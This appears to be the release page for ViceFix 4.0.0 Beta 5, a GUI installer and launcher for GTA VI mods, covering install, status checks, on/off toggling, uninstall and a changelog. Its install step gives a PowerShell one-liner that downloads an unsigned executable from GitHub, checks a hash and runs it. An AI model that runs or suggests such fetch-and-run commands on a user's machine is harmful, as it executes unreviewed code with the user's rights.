# ViceFix 4.0.0 Beta 5 for Windows x64 (GUI Installer & Launcher)

This is an unsigned, 100% offline Story Mode preview for GTA VI `1.0.2.1`. It ships as a single-file desktop **GUI installer & launcher (`ViceFixSetup.exe`)** with the ViceFix engine and official **VISE 1.3.0** compiled directly inside — zero console prompts, zero separate downloads, and zero developer tools required.

Works automatically with **LMB**, **LMB Moonshot Native**, **Vodka Continued**, **Tequila**, **VIctory / ReVIctory**, **CNF 2.0**, **Darner**, **Clancy**, and **WingVIn** (including automatic Desktop & Start Menu shortcut discovery). The 3D phone uses the Microsoft Edge WebView2 Runtime (pre-installed on Windows 10/11).

## Install (Opens the GUI Immediately)

1. Start unmodified GTA VI once, finish first-run screens to Story Mode, then close the game and your launcher.
2. Paste the single line below into **PowerShell** (or download [ViceFixSetup.exe](https://github.com/AC-Tech-Pro/ViceFix/releases/download/beta-4.0.0-5/ViceFixSetup.exe) directly from the [GitHub prerelease](https://github.com/AC-Tech-Pro/ViceFix/releases/tag/beta-4.0.0-5) and double-click it). The command downloads the installer, verifies its SHA-256, and **immediately opens the ViceFix GUI** — nothing else runs in the terminal.

```powershell
$f="$env:LOCALAPPDATA\ViceFixSetup.exe"; curl.exe -fL "https://github.com/AC-Tech-Pro/ViceFix/releases/download/beta-4.0.0-5/ViceFixSetup.exe" -o $f; if ($LASTEXITCODE -eq 0 -and (Get-FileHash -LiteralPath $f).Hash -eq 'A08AF891A7094119E1FD58EFF7638D4DF8C883D3FE89E2E569DECFDE8EFF4CDC') { Start-Process -FilePath $f } else { throw 'ViceFix download or checksum failed' }
```

The installer SHA-256 is `A08AF891A7094119E1FD58EFF7638D4DF8C883D3FE89E2E569DECFDE8EFF4CDC`.

3. Inside the **ViceFix** window:
   - Click **Install ViceFix** for 1-click setup (saves are backed up automatically and your original game files stay untouched), or click **Custom setup** to pick features, graphics, controls, and language.
   - If your GTA VI install wasn't found automatically, click **Select GTA VI Folder** and choose the folder where you normally launch GTA VI from.
4. Once setup finishes, click **Play GTA VI** right inside ViceFix — it boots straight into GTA VI directly without opening another launcher. In-game, open **Pause → Mods**, visit the **Ocean Beach Casino** pier, open the **Sunshine** phone app, or press **F6** for First-Person.

## Check Status (Live Built-In Check)

To confirm GTA VI loaded ViceFix properly (or see why mods were blocked):

1. Open **ViceFix** → **Home** → click **Check status**.
2. It verifies live whether all ViceFix files are intact, whether LMB `Clean Session` / `xinput1_4.dll.off` is blocking mods, and whether your last launch loaded `VISE 1.3.0` + `ModManagerBridge`.
3. Click **Copy Report** to copy a short privacy-safe diagnostic report if you ever need help.

## Turn Off / Turn On ViceFix (Original Game Mode)

Want to play unmodified GTA VI without uninstalling?

1. Close GTA VI.
2. Open **ViceFix** (`%LOCALAPPDATA%\ViceFix\ViceFixHub.exe` or `%LOCALAPPDATA%\ViceFixSetup.exe`).
3. Flip the **On / Off** switch on the **Home** screen to **Off** — GTA VI now boots completely unmodified while keeping your settings and saves intact.
4. Flip it back to **On** anytime to re-enable ViceFix.

## Repair or Clean Uninstall

- **Repair files:** Click **Repair files** on the Home screen after any game/port update to restore missing files without overwriting your in-game graphics settings.
- **100% Save-Safe Uninstall:** Open **ViceFix** → **Uninstall** (or Windows **Settings → Apps → Installed Apps → ViceFix**). Uninstall removes every ViceFix file, restores your original configs byte-for-byte, and **never touches your GTA VI story saves**.

## What Changed in Beta 5

- **Direct GTA VI Launch (No Launcher-in-Launcher):** Clicking **Play GTA VI** now starts GTA VI directly (`bin\larp.exe run --execute --config lmb.toml ...` with no console window, or `<root>\larp.exe` / Vodka / VIctory directly) instead of opening LMB Launcher or another launcher first.
- **Simpler, Zero-Jargon Interface:** Plain everyday English throughout — removed technical "runner" / "port" / "hardlink" jargon and button clutter; simplified Custom setup from 5 steps to 3 (**Features → Settings → Install**); single **On / Off** switch on Home; smooth off-UI-thread install progress.
- **Smarter Auto-Discovery & Reliability Fixes:** Automatically resolves GTA VI folders from Desktop & Start Menu `.lnk` shortcuts, stores WebView2 data cleanly inside `%LOCALAPPDATA%\ViceFix\webview` (no stray `.WebView2` folder beside the installer), automatically closes orphaned `vicefix_phone_host.exe` helpers, detects LMB 0.9.1 `clean_launch = true`, and resets cleanly to **Home** after reinstall.
- **Fresh-Machine Real-Mouse-Click Verified (`12/12` Pass):** Verified end-to-end via `tools/lab/fresh_install_e2e.py` on a 100% pure vanilla LMB clone using real Windows mouse clicks through Welcome, Custom Setup, Direct GTA VI Boot (`VISE 1.3.0`, `12/12` plugins loaded, `failed=0`), green `Confirmed!` Status, `On → Off → On` toggle, clean byte-exact Uninstall, and 1-Click Express Reinstall.
